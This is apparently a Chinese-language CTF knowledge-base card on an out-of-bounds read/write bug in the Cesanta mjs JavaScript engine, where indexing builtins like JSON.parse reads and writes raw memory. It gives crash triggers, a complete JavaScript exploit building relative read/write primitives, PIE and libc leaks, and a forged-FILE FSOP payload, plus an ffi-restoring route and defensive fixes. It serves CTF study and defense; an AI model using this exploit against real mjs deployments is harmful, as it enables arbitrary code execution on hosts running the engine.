---
id: ctf-pwn-mjs-foreign-getprop-oob-relative-rw-fsop-ffi-restore
title: mjs JS 引擎 foreign 类型下标越界：JSON.parse[idx] 任意相对读 / JSON.parse[idx]=val 字节写（idx 为 int，±2GB），泄漏 PIE/libc 后借 cs_log_file 伪造 FILE 做 FSOP，或 getMJS 取 mjs 对象恢复 mjs->dlsym 重新启用 ffi
type: scenario
domain: ctf
path: ctf/pwn
technique: mjs-foreign-getprop-oob-relative-rw-fsop
tags:
- pwn
- javascript-engine
- mjs
- oob
- arbitrary-rw
- fsop
- pie-leak
- libc-leak
- ffi
- foreign
- relative-write
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1314
  verified_at: '2026-12-15T23:56:29+08:00'
  notes: 已对照原文全文与5张图片核对：GitHub issue 列表（#126/#131 getprop_builtin_foreign OOB、内容已删）、HongxuChen fuzzer issue 列表、cs_log_file/cs_log_level 数据段布局、cs_log_print_prefix 伪代码均与卡片一致；diff.patch、getprop_builtin_foreign 读/写越界源码、exp 中 relread/relwrite 与 FSOP s 数组、getMJS/mjs->dlsym 恢复路线均与原文相符（PoC 省略了原文 base=code+0x1a370 行与 print，地址为原文本地固定值，卡片已注明需按 ASLR/libc 调整）。dedup 其余候选仅 related（不同题的 FSOP/堆越界卡），非重复；无CTF/比赛名，domain=ctf 与 path 一致，无sources，无affected_versions/CVE。未验证点：原文未附 ffi 路线完整 PoC；本方未在实机复现。已 verify。
url: /docs/ctf/pwn/ctf-pwn-mjs-foreign-getprop-oob-relative-rw-fsop-ffi-restore/
draft: false
kb_aliases:
- mjs foreign OOB
- getprop_builtin_foreign
- JSON.parse 越界读写
- mjs_ffi dlsym 恢复
- getMJS foreign
- cs_log_file FSOP
- mjs 任意读写
- Cesanta mjs 漏洞
---

## 一句话结论

mjs（Cesanta 的小型 JS 引擎）里 `JSON.parse` 等内置函数以 foreign 函数值（`mjs_mk_foreign_func`）存在；对 foreign 值做下标访问会走 `getprop_builtin_foreign`（读：`*(ptr + idx)`）与 `exec_expr` 的 SETPROP（写：`*(ptr + ikey) = (uint8_t)ival`），两者都**没有边界检查**，property 名被直接转成 `int idx`。于是 `JSON.parse[offset]` 可读任意 `mjs_op_json_parse 地址 + offset` 的字节、`JSON.parse[offset] = byte` 可写字节，形成以内置函数地址为基、`int` 范围的相对任意读/写（±2GB）。据此可读数据段 `opcodetostr.names` 指针泄漏 PIE、读 GOT 泄漏 libc；利用路线一改写数据段 `cs_log_file`（`FILE*`）与 `cs_log_level` 触发 `cs_log_print_prefix` 的 `fwrite` 对伪造 FILE 做 FSOP；路线二用 `getMJS()` 拿到 mjs 核心对象（foreign 指针），把被补丁置 NULL 的 `mjs->dlsym` 写回即可重新启用 `ffi` 调原生函数。

## 原理

- **题目与补丁**：目标是 cesanta/mjs（commit fd0bf16）打了 diff.patch 的 JS 解释器，除 canary 外保护全开（Full RELRO，无 GOT 覆写）。补丁修掉了 `mjs_execute` retval 的 `vptr` 空指针、`mjs_next` 迭代器空指针、`mjs_string_index_of`（`str_len > strlen(str)`）、`mjs_mkstr`（`len = 0`），并把 `mjs_set_ffi_resolver` 改成 `mjs->dlsym = NULL` 禁用 ffi；但留下 issue #126/#131「OOB access / Attribute address read in function getprop_builtin_foreign()」未修。
- **foreign 值**：`mjs_init_builtin` 用 `mjs_mk_foreign_func(mjs, (mjs_func_ptr_t) mjs_op_json_parse)` 把 `JSON.parse` 等注册为 foreign 函数值（同类的还有 `JSON.stringify`、`Object.create`、`isNaN`、`getMJS`、`ffi` 等），foreign 值内部存的是原始指针（函数地址）。
- **读越界**：`getprop_builtin_foreign`（`mjs_exec.c` 约 496–501 行）：
  ```c
  int idx = cstr_to_ulong(name, name_len, &isnum);
  ...
  uint8_t *ptr = (uint8_t *) mjs_get_ptr(mjs, val);
  *res = mjs_mk_number(mjs, *(ptr + idx));   // 无边界检查
  ```
  `ptr` 是 foreign 指向的函数地址（如 `mjs_op_json_parse`），`idx` 来自属性名（`JSON.parse[333333333]`），直接返回 `*(ptr+idx)`。
- **写越界**：`JSON.parse[offset] = val` 走 exec_expr 的赋值分支（约 342–347 行），值限制在 0..255 后执行 `*(ptr + ikey) = (uint8_t) ival;`，同样是 foreign 指针 + int 偏移的字节写。
- **可利用范围**：`idx` 是 32 位 `int`，偏移范围 ±2GB；PIE 段到数据段/堆可达，但到 libc（0x7f...）距离远超 int，所以不能直接越界写 libc（文章明确否定了写 libc 函数指针的计划）；Full RELRO 也排除了 GOT 覆写。
- **泄漏**：数据段有 `opcodetostr.names` 等指向 .rodata/代码的指针数组（可读），读其中指针可推 PIE/代码基址；GOT 表项可读（如 ftell → libc 偏移 `0x7f680`，远程 libc 2.27 与本地不一致需重算偏移）。
- **FSOP 路线**：数据段全局 `cs_log_level`（enum：LL_NONE=-1、LL_ERROR=0、LL_WARN=1、LL_INFO=2、LL_DEBUG=3、LL_VERBOSE_DEBUG=4）与 `cs_log_file`（`FILE *`，初始为 NULL，首次使用时被设为 stderr）。`cs_log_print_prefix` 判断 `level > cs_log_level` 时直接返回，否则 `fwrite(prefix, 1, sizeof(prefix), cs_log_file)`。程序大量调用 logging 宏，可用 `relwrite` 把 `cs_log_file` 改成指向数据段中伪造的 FILE 结构、并调高 `cs_log_level` 触发 `fwrite`，从而借伪造 FILE 的 vtable/字段做 FSOP（原文最终代码把 fake FILE 写在 `code+0x22c800`，见 PoC 的 `s` 数组）。
- **ffi 路线**：`getMJS` 内置函数实现为 `mjs_get_mjs`：`mjs_return(mjs, mjs_mk_foreign(mjs, mjs));`——直接把 mjs 核心结构体指针作为 foreign 返回。既然能得到 foreign 指针（可在其上做同样的相对读/写），又能越界读 GOT 得到 libc，把补丁置空的 `mjs->dlsym` 写回（恢复 dlsym 解析器）即可让 `ffi` 恢复可用，调用任意原生函数（文章称“非常简洁明了的利用方法”，未附完整代码）。
- **为什么成立**：引擎用“foreign 值 = 裸指针 + 任意属性名当数字下标”处理内建函数，却没有校验下标是否落在对象范围内；同时内建对象地址位于 PIE 代码段，与其数据段/堆/PIE+GOT 在 ±2GB 内，构成可泄漏、可写的相对地址空间。

## 触发条件

- 目标程序嵌入或运行 Cesanta mjs（本例 commit fd0bf16 + 补丁版本），可执行用户提交的 JS 脚本。
- 存在 `getprop_builtin_foreign` 的越界读与对应的越界写路径（foreign 值可被数字属性名索引，且 `idx` 未做边界检查）。
- 二进制为 PIE + Full RELRO（题目环境），需要先泄漏 PIE/libc；数据段存在可作 FSOP 目标的 `FILE*` 全局（如 `cs_log_file` + 日志函数），或存在 `getMJS` 类能泄露/操作核心结构的 builtin。
- 攻击者可在该 JS 引擎上执行脚本（题目为远程 pwn 服务/本地解题）。

## 利用步骤

1. **定位漏洞**：查看项目 issue（出题人的 `getprop_builtin_foreign` OOB issue 内容被删）与 diff.patch 排除已修项；用公开 fuzzer crash 仓库（ntu-sec/pocs 的 mjs-8d847f2 崩溃样本，如 `read_mjs.c:9644_1.js`）在目标上复现 SIGSEGV。
2. **最小触发**：`let s; let o=(s); let z = JSON.parse[333333333%3333333333] === 'xx'` 触发 `getprop_builtin_foreign` 读越界；`JSON.parse[0x12345] = 0x99` 触发 `exec_expr` 写越界（gdb 中 RAX=JSON.parse 的 foreign 指针即 `mjs_op_json_parse`，RSI/RDX 为下标）。
3. **封装原语**：用 `JSON.parse[offset+i]` 逐字节读拼 8 字节 `relread(offset)`；用 `JSON.parse[offset+i] = (val>>(8*i))&0xff` 逐字节写 `relwrite(offset, val)`（原文最终代码见 PoC）。
4. **泄漏地址**：读数据段指针（如 `opcodetostr.names`）得 PIE/代码基址；读 GOT 表项（如 ftell）减 libc 偏移得 libc 基址（远程 libc 2.27 与本地不同需调整偏移）。
5. **FSOP 或 ffi**：
   - FSOP：在数据段（如 `code+0x22c800`）布置伪造 FILE 结构（原文 `s` 数组：含 wide_data/vtable 等字段与 libc+0x1b3e9a、libc+4096864、libc+324672 等值），`relwrite(pfile, fake_file_addr)` 改写 `cs_log_file`、`relwrite(log_level, ...)` 调高 `cs_log_level` 触发 `cs_log_print_prefix` → `fwrite` 进入伪造 FILE 的 FSOP 路径拿 shell；之后可按需恢复 `cs_log_level`。
   - ffi：调用 `getMJS()` 得到指向 mjs 结构体的 foreign 值，用相对写把 `mjs->dlsym` 恢复为 dlsym/解析器地址（地址可由 GOT/libc 泄漏推算），随后 `ffi("system", ...)` 之类的调用即可调用原生函数。

## PoC

崩溃/越界验证（原文）：

```javascript
let s ;
let o = (s);
let z = JSON.parse[333333333%3333333333] === 'xx'
```

```javascript
JSON.parse[0x12345] = 0x99
```

原语与 FSOP 最终 exp（原文代码，最终地址需按目标 libc/ASLR 调整）：

```javascript
function relread(offset) {
    let a = [];
    let i = 0;
    for(i=0; i<8; i++) {
        let z = JSON.parse[offset+i];
        a[i] = z;
    }
    let ret = 0;
    for(i=0; i<a.length; i++) {
        ret += a[i] <<(i<<3);
    }
    return ret;
}
function relwrite(offset, val) {
    let i = 0;
    for(i=0; i<8; i++) {
        JSON.parse[offset+i] = (val>>(i<<3))&0xff;
    }
}
let base = 0x55555556e370;
let got = 0x55555577fef8;
let pnop = 0x5555557800e0;
let code = relread(pnop-base) - 0x27af0;   // 数据段指针 -> PIE/code base
let tmp = relread(got-base);
let libc = tmp - 0x7f680;                  // ftell GOT -> libc
let log_level = code + 0x22c220;
let pfile = code + 0x22c228;               // &cs_log_file
let fake_file_addr = code + 0x22c800;
let s = [0, 0, 0, 0, 0, 0xffffffffffffffff, 0, 0, (libc+0x1b3e9a-100)/2, 0, 0, 0, 0, 0, 0, 0, 0, code+0x22cc00, 0, 0, 0, 0, 0, 0, 0, 0, 0, libc+4096864, libc+324672, 0];
for(let i=0; i < s.length; i++) relwrite(fake_file_addr+8*i-base, s[i]);
relwrite(pfile-base, fake_file_addr);
relwrite(log_level-base, 999);
relwrite(log_level-base, 0);
```

## 变体与关联

- **路线二（getMJS + 恢复 dlsym）**：`getMJS` → `mjs_get_mjs` 返回 `mjs_mk_foreign(mjs, mjs)`（mjs 核心结构体作为 foreign 值）；补丁只把 `mjs->dlsym` 置 NULL 来禁用 ffi，用相对写恢复 `mjs->dlsym` 后 `ffi` 恢复可用，比 FSOP 简洁（原文只给思路未贴完整 PoC，可作下一步研究方向）。
- **其它可用 base**：`JSON.parse` 之外的 `JSON.stringify`、`Object.create`、`isNaN` 等也是 `mjs_mk_foreign_func`，同理可作为 foreign OOB 基址（差别只是代码地址不同）。
- **已知依赖补丁**：`mjs_execute` 的 retval vptr 补丁、`mjs_next` 空指针补丁、`mjs_string_index_of` 的 `str_len > strlen(str)` 检查、`mjs_mkstr` 的 len=0 补丁——这些原 issue 漏洞在本题版本已被修掉，不能再用。
- **关联**：[[binary-pwn-single-byte-arbitrary-write-lazy-binding-dt-debug-fsop]]（FSOP 同类利用）、[[ctf-pwn-byte-offset-check-int-heap-overflow-stdin-fsop]]（glibc stdin FSOP）；JS 引擎/解释器内存破坏类 pwn 可对照 [[ctf-pwn-bytecode-sandbox-header-memsize-stack-oob-rop]]。
- **边界**：`idx` 限于 int（±2GB）不能直接写 libc；Full RELRO 下不能打 GOT 写；远程与本地 libc 版本不同需重新确定偏移（原文远程 2.27）；ASLR 下硬编码地址不可移植，需先泄漏。

## 检测与防御

- **修复**：对 `getprop_builtin_foreign`（及对应 write 路径）做边界/类型校验——foreign 指针不能按属性名下标直接读写，只允许合法对象/数组索引；给 `mjs` 的 foreign 值加 size 元信息并检查 `idx < size`；版本升级到已修复或移除 `getMJS` 等泄漏内部结构的 builtin（本题作者的补丁仍留了该面）。
- **检测/审计**：审计 JS 引擎内建函数的属性访问路径，搜索 `mjs_get_ptr(...) + idx`/`ikey` 且无 bounds 检查的代码；对二进制做保护检查（PIE/RELRO/canary）与 crash 复现；运行时对可疑的巨量/越界下标（如 `333333333`）与快速逐字节读写循环（`relread` 形态）告警。
- **加固**：最小化 JS 脚本执行权限（沙箱/容器/降权）、限制可提交脚本的来源与执行者、开启 ASLR 与完整缓解、及时同步上游安全修复。
